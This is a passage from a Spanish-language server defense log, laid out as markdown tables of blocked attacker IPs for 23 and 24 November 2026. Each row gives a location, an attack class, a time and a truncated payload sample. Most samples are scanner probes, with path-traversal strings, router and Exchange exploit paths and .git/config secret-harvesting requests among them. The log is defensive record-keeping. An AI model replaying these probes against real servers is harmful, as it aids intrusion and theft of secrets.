| 26 | United States (Boydton) | `172.203.208.99` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-24 23:17:18` | 1 | `MGLNDD_5.40.23.121_80` | Bloqueado (`DROP` + `444`) |
| 27 | Belgium (Brussels) | `34.22.116.199` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-24 23:02:11` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 28 | United States (Dallas) | `109.105.210.94` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-24 22:29:50` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 29 | China (Guangzhou) | `81.71.83.149` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-24 21:52:51` | 1 | `POST /ztp/cgi-bin/handle HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 30 | India (Bengaluru) | `159.89.170.54` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-24 17:05:27` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 31 | Venezuela (Los Teques) | `200.8.234.47` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-24 16:22:58` | 1 | `GET /boaform/adminformLogout//boaform/admin/l...` | Bloqueado (`DROP` + `444`) |
| 32 | United States (Phoenix) | `20.169.55.114` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-24 16:11:08` | 1 | `GET /developmentserver/metadatauploader HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 33 | United States (San Antonio) | `20.64.98.15` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-24 15:51:37` | 1 | `GET /ReportServer HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 34 | United States (San Antonio) | `40.119.42.73` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-24 15:44:14` | 1 | `GET /version HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 35 | Pakistan (Lahore) | `153.117.67.135` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-24 15:18:04` | 1 | `POST /GponForm/diag_Form?images/ HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 36 | Brazil (Joinville) | `187.108.1.142` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-24 15:16:03` | 1 | `GET /admin/config.php HTTP/1.0` | Bloqueado (`DROP` + `444`) |
| 37 | Belgium (Brussels) | `207.175.76.72` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-24 15:01:36` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 38 | United States (San Antonio) | `52.248.44.62` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-24 14:52:02` | 1 | `POST / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 39 | United States (Boydton) | `20.106.226.249` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-24 14:48:08` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 40 | United States (Des Moines) | `4.150.188.1` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-24 13:45:37` | 1 | `GET /actuator/health HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 41 | United States (Ashburn) | `3.95.18.224` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-24 13:26:58` | 1 | `GET /robots.txt HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 42 | United States (Ashburn) | `100.53.126.38` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-24 13:26:53` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 43 | United States (Ashburn) | `184.72.95.177` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-24 13:26:40` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 44 | United States (Ashburn) | `50.19.52.168` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-24 13:26:05` | 1 | `GET /favicon.ico HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 45 | Brazil (São Paulo) | `154.80.128.192` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-24 13:08:50` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 46 | United States (San Antonio) | `40.124.116.134` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-24 12:42:47` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 47 | United States (Gunnison) | `74.82.47.5` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-24 12:38:31` | 1 | `\x16\x03\x01\x00{\x01\x00\x00w\x03\x03\x84\xD...` | Bloqueado (`DROP` + `444`) |
| 48 | United States (Richardson) | `66.228.53.78` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-24 12:35:26` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 49 | United Kingdom (City of London) | `5.226.140.44` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-24 11:38:55` | 1 | `<policy-file-request/>\x00` | Bloqueado (`DROP` + `444`) |
| 50 | United Kingdom (City of London) | `217.146.80.103` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-24 11:38:55` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 51 | United Kingdom (City of London) | `194.50.235.143` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-24 11:38:55` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 52 | United Kingdom (City of London) | `188.240.59.5` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-24 11:38:55` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 53 | United States (San Antonio) | `40.124.187.1` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-24 11:36:04` | 1 | `GET /developmentserver/metadatauploader HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 54 | United States (North Bergen) | `104.248.227.247` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-24 11:27:31` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 55 | United States (Dallas) | `155.138.243.205` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-24 11:19:23` | 1 | `GET /remote/login?lang=en HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 56 | Belgium (Brussels) | `34.62.23.77` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-24 10:51:16` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 57 | China (Wenquan) | `117.27.135.83` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-24 10:38:04` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 58 | United States (San Jose) | `138.2.225.106` | Abuso de Proxy Abierto / SOCKS / WebDAV (CONNECT, PROPFIND) | `2026-11-24 09:27:10` | 1 | `CONNECT ip.ifconfig.dpdns.org:443 HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 59 | France (Paris) | `77.239.124.184` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-24 09:03:24` | 1 | `GET /api/auth/validate-sso/..%2f..%2f..%2fpro...` | Bloqueado (`DROP` + `444`) |
| 60 | United States (San Antonio) | `40.119.40.27` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-24 09:00:42` | 1 | `GET /owa/auth/logon.aspx HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 61 | United Kingdom (City of London) | `5.226.140.24` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-24 08:50:07` | 1 | `\x00\x0E8}#\xE3\x81\xB4I\x98\x00\x00\x00\x00\...` | Bloqueado (`DROP` + `444`) |
| 62 | United Kingdom (City of London) | `31.14.254.2` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-24 08:50:07` | 1 | `\x16\x03\x01\x02\xA2\x01\x00\x02\x9E\x03\x03\...` | Bloqueado (`DROP` + `444`) |
| 63 | United Kingdom (City of London) | `185.216.145.170` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-24 08:50:07` | 1 | `\x16\x03\x01\x02\x9F\x01\x00\x02\x9B\x03\x03M...` | Bloqueado (`DROP` + `444`) |
| 64 | United Kingdom (City of London) | `188.240.59.10` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-24 08:50:07` | 1 | `\x16\x03\x01\x02\x90\x01\x00\x02\x8C\x03\x03\...` | Bloqueado (`DROP` + `444`) |
| 65 | United Kingdom (City of London) | `194.50.235.135` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-24 08:50:07` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 66 | United Kingdom (City of London) | `185.216.145.188` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-24 08:49:44` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 67 | United States (Des Moines) | `20.80.92.173` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-24 08:40:01` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 68 | United States (Santa Clara) | `205.210.31.138` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-24 08:05:21` | 1 | `GET / HTTP/1.0` | Bloqueado (`DROP` + `444`) |
| 69 | Belgium (Brussels) | `34.140.104.115` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-24 07:20:31` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 70 | The Netherlands (Amsterdam) | `45.204.146.31` | Abuso de Proxy Abierto / SOCKS / WebDAV (CONNECT, PROPFIND) | `2026-11-24 06:47:01` | 1 | `GET http://azenv.net/ HTTP/1.0` | Bloqueado (`DROP` + `444`) |
| 71 | Belgium (Brussels) | `34.78.187.42` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-24 06:17:40` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 72 | The Netherlands (Amsterdam) | `45.156.128.47` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-24 06:02:33` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 73 | United States (Los Angeles) | `172.236.228.193` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-24 06:00:38` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 74 | Bangladesh (Dhaka) | `43.224.117.10` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-24 05:43:31` | 1 | `GET / HTTP/1.0` | Bloqueado (`DROP` + `444`) |
| 75 | Argentina (Comodoro Rivadavia) | `216.244.255.242` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-24 05:00:26` | 1 | `GET /boaform/adminformLogout//boaform/admin/l...` | Bloqueado (`DROP` + `444`) |
| 76 | United States (Los Angeles) | `172.236.228.198` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-24 04:49:01` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 77 | Germany (Frankfurt am Main) | `46.101.111.104` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-24 04:14:08` | 1 | `GET /v2/_catalog HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 78 | Germany (Frankfurt am Main) | `64.226.125.197` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-24 04:14:08` | 1 | `GET /cgi-bin/authLogin.cgi HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 79 | Germany (Frankfurt am Main) | `167.99.140.109` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-24 04:14:08` | 1 | `POST / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 80 | Sweden (Stockholm) | `93.158.90.153` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-24 04:03:31` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 81 | Sweden (Stockholm) | `93.158.90.135` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-24 04:03:30` | 1 | `\x16\x03\x01\x01\x00\x01\x00\x00\xFC\x03\x03\...` | Bloqueado (`DROP` + `444`) |
| 82 | Sweden (Stockholm) | `93.158.90.144` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-24 04:03:30` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 83 | United States (San Antonio) | `52.248.42.25` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-24 03:47:08` | 1 | `GET /autodiscover/autodiscover.json?@zdi/Powe...` | Bloqueado (`DROP` + `444`) |
| 84 | United States (Minkler) | `47.77.227.227` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-24 03:46:12` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 85 | United States (Phoenix) | `4.148.17.104` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-24 01:48:46` | 1 | `MGLNDD_5.40.23.121_80` | Bloqueado (`DROP` + `444`) |
| 86 | China (Qingyuan) | `113.221.98.164` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-24 01:17:28` | 1 | `GET /boaform/adminformLogout//boaform/admin/l...` | Bloqueado (`DROP` + `444`) |
| 87 | United States (Pleasanton) | `199.165.159.105` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-24 01:01:41` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 88 | Mozambique (Maputo) | `197.158.27.177` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-24 00:28:41` | 1 | `GET /boaform/adminformLogout//boaform/admin/l...` | Bloqueado (`DROP` + `444`) |

### 🛡️ Día 2026-11-23 (103 IPs atacantes registradas y bloqueadas)

| # | País | IP Atacante | Tipo de Ataque | Hora Detección (CET) | Reqs | Vector / Muestra de Payload | Estado |
| :-: | :--- | :--- | :--- | :--- | :-: | :--- | :--- |
| 1 | United States (Los Angeles) | `154.51.243.135` | Inyección Protocolo Binario (RDP / SMB NTLM / MongoDB) | `2026-11-23 01:48:14` | 58 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 2 | United States (Los Angeles) | `165.154.163.137` | Inyección Protocolo Binario (RDP / SMB NTLM / MongoDB) | `2026-11-23 00:16:23` | 41 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 3 | France (Massy) | `216.180.246.210` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-23 04:18:18` | 20 | `GET / HTTP/1.0` | Bloqueado (`DROP` + `444`) |
| 4 | United States (Chicago) | `45.156.129.118` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-23 02:36:07` | 14 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 5 | Hong Kong (Hong Kong) | `123.58.210.106` | Inyección Protocolo Binario (RDP / SMB NTLM / MongoDB) | `2026-11-23 20:56:40` | 11 | `\x16\x03\x01\x00\xFC\x01\x00\x00\xF8\x03\x03'...` | Bloqueado (`DROP` + `444`) |
| 6 | United States (Chicago) | `45.156.129.115` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-23 02:36:39` | 11 | `GET /favicon.ico HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 7 | United States (Chicago) | `45.156.129.117` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-23 02:37:12` | 9 | `GET /owa/ HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 8 | Germany (Frankfurt am Main) | `151.243.11.148` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-23 20:08:23` | 8 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 9 | United States (Chicago) | `45.156.129.116` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-23 02:36:24` | 7 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 10 | United Kingdom (London) | `35.203.210.235` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-23 18:48:55` | 6 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 11 | United Kingdom (London) | `35.203.210.151` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-23 14:30:38` | 6 | `GET / HTTP/1.0` | Bloqueado (`DROP` + `444`) |
| 12 | United States (Ann Arbor) | `66.132.195.196` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-23 02:52:04` | 6 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 13 | United States (Ann Arbor) | `66.132.172.223` | Robo de Secretos / Repositorios (.env, .git, .kube) | `2026-11-23 23:03:33` | 4 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 14 | Netherlands (Groningen) | `35.214.171.73` | Inyección Protocolo Binario (RDP / SMB NTLM / MongoDB) | `2026-11-23 13:47:23` | 4 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 15 | Netherlands (Groningen) | `34.3.89.66` | Inyección Protocolo Binario (RDP / SMB NTLM / MongoDB) | `2026-11-23 13:23:18` | 4 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 16 | Netherlands (Groningen) | `35.214.182.58` | Inyección Protocolo Binario (RDP / SMB NTLM / MongoDB) | `2026-11-23 13:09:24` | 4 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 17 | Singapore (Singapore) | `178.128.95.222` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-23 10:34:27` | 4 | `GET /aaa9 HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 18 | United States (Ann Arbor) | `66.132.159.174` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-23 03:43:45` | 4 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 19 | Germany (Frankfurt am Main) | `206.189.57.162` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-23 00:54:18` | 4 | `GET /aaa9 HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 20 | The Netherlands (Amsterdam) | `45.156.128.63` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-23 23:31:21` | 3 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 21 | United Kingdom (Leeds) | `87.236.176.239` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-23 14:01:41` | 3 | `GET / HTTP/1.0` | Bloqueado (`DROP` + `444`) |
| 22 | Malaysia (Kuala Lumpur) | `47.254.239.26` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-23 13:34:11` | 3 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 23 | Netherlands (Groningen) | `35.214.238.168` | Inyección Protocolo Binario (RDP / SMB NTLM / MongoDB) | `2026-11-23 13:17:31` | 3 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 24 | China (Haidian) | `118.145.104.37` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-23 11:08:30` | 3 | `POST /cgi-bin/.%2e/.%2e/.%2e/.%2e/.%2e/.%2e/....` | Bloqueado (`DROP` + `444`) |
| 25 | The Netherlands (Amsterdam) | `152.42.133.148` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-23 06:01:13` | 3 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 26 | The Netherlands (Amsterdam) | `85.11.167.204` | Robo de Secretos / Repositorios (.env, .git, .kube) | `2026-11-23 23:44:20` | 2 | `GET /.git/config HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 27 | The Netherlands (Amsterdam) | `45.156.128.61` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-23 23:31:39` | 2 | `\x16\x03\x01\x00\xD2\x01\x00\x00\xCE\x03\x03<...` | Bloqueado (`DROP` + `444`) |
| 28 | The Netherlands (Amsterdam) | `45.156.128.64` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-23 23:31:28` | 2 | `\x16\x03\x01\x00\x9D\x01\x00\x00\x99\x03\x03\...` | Bloqueado (`DROP` + `444`) |
| 29 | Germany (Frankfurt am Main) | `213.165.77.240` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-23 21:28:05` | 2 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 30 | United States (Minkler) | `47.88.90.74` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-23 19:57:02` | 2 | `\x16\x03\x01\x00\xEE\x01\x00\x00\xEA\x03\x03I...` | Bloqueado (`DROP` + `444`) |
| 31 | United States (Los Angeles) | `109.105.209.43` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-23 17:27:17` | 2 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 32 | Netherlands (Groningen) | `34.1.254.67` | Inyección Protocolo Binario (RDP / SMB NTLM / MongoDB) | `2026-11-23 13:57:23` | 2 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 33 | Netherlands (Groningen) | `35.214.207.68` | Inyección Protocolo Binario (RDP / SMB NTLM / MongoDB) | `2026-11-23 13:33:22` | 2 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 34 | United States (Washington) | `34.21.51.163` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-23 11:01:54` | 2 | `\x16\x03\x01\x00M\x01\x00\x00I\x03\x03\xFF\x1...` | Bloqueado (`DROP` + `444`) |
| 35 | The Netherlands (Amsterdam) | `80.82.77.33` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-23 10:12:43` | 2 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 36 | Romania (Bucharest) | `178.17.240.71` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-23 09:52:42` | 2 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 37 | United States (Los Angeles) | `172.236.228.222` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-23 06:39:50` | 2 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 38 | United States (Santa Clara) | `146.190.166.168` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-23 05:28:21` | 2 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 39 | Singapore (Singapore) | `159.223.89.184` | Robo de Secretos / Repositorios (.env, .git, .kube) | `2026-11-23 03:29:34` | 2 | `GET /.git/config HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 40 | United States (Ann Arbor) | `66.132.224.90` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-23 02:51:23` | 2 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 41 | United States (The Dalles) | `136.69.151.7` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-23 02:13:01` | 2 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 42 | The Netherlands (Eygelshoven) | `45.74.28.162` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-23 01:26:46` | 2 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 43 | United States (San Diego) | `71.6.199.87` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-23 23:33:34` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 44 | The Netherlands (Amsterdam) | `45.156.128.62` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-23 23:31:39` | 1 | `\x16\x03\x01\x00\x9A\x01\x00\x00\x96\x03\x03\...` | Bloqueado (`DROP` + `444`) |
| 45 | Finland (Helsinki) | `80.66.83.43` | Inyección Protocolo Binario (RDP / SMB NTLM / MongoDB) | `2026-11-23 22:41:32` | 1 | `\x03\x00\x00/*\xE0\x00\x00\x00\x00\x00Cookie:...` | Bloqueado (`DROP` + `444`) |
| 46 | United States (Boydton) | `172.206.227.239` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-23 22:15:25` | 1 | `GET /ecp/Current/exporttool/microsoft.exchang...` | Bloqueado (`DROP` + `444`) |
| 47 | Spain (Zaragoza) | `18.101.218.233` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-23 20:59:04` | 1 | `\x16\x03\x01\x05\xD5\x01\x00\x05\xD1\x03\x03\...` | Bloqueado (`DROP` + `444`) |
| 48 | The Netherlands (Amsterdam) | `185.226.197.101` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-23 18:45:52` | 1 | `GET /api/ HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 49 | The Netherlands (Amsterdam) | `185.226.197.100` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-23 18:45:50` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 50 | United States (Santa Clara) | `205.210.31.87` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-23 18:41:57` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 51 | United States (Phoenix) | `51.57.80.208` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-23 17:34:04` | 1 | `POST / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 52 | Pakistan (Karachi) | `202.47.54.214` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-23 17:03:42` | 1 | `GET /boaform/admin/formLogin?username=ec8&psd...` | Bloqueado (`DROP` + `444`) |
| 53 | Belgium (Brussels) | `104.199.17.198` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-23 15:57:40` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 54 | Moldova (Chisinau) | `80.97.161.175` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-23 15:48:27` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 55 | United States (Minkler) | `47.89.193.239` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-23 15:48:20` | 1 | `GET /static/admin/javascript/hetong.js HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 56 | Germany (Berlin) | `194.187.176.193` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-23 15:28:40` | 1 | `GET /rest/applinks/1.0/manifest HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 57 | United States (San Diego) | `71.6.142.213` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-23 15:10:30` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 58 | United States (Ashburn) | `98.92.132.243` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-23 15:07:33` | 1 | `HEAD / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 59 | Switzerland (Zurich) | `176.223.173.164` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-23 14:33:48` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 60 | United States (Chicago) | `187.14.237.242` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-23 14:33:39` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 61 | United States (Boydton) | `20.127.165.112` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-23 14:22:43` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 62 | China (Chaowai) | `103.203.56.1` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-23 14:08:00` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 63 | United Kingdom (London) | `213.166.84.41` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-23 14:07:37` | 1 | `\x16\x03\x01\x02\x90\x01\x00\x02\x8C\x03\x03\...` | Bloqueado (`DROP` + `444`) |
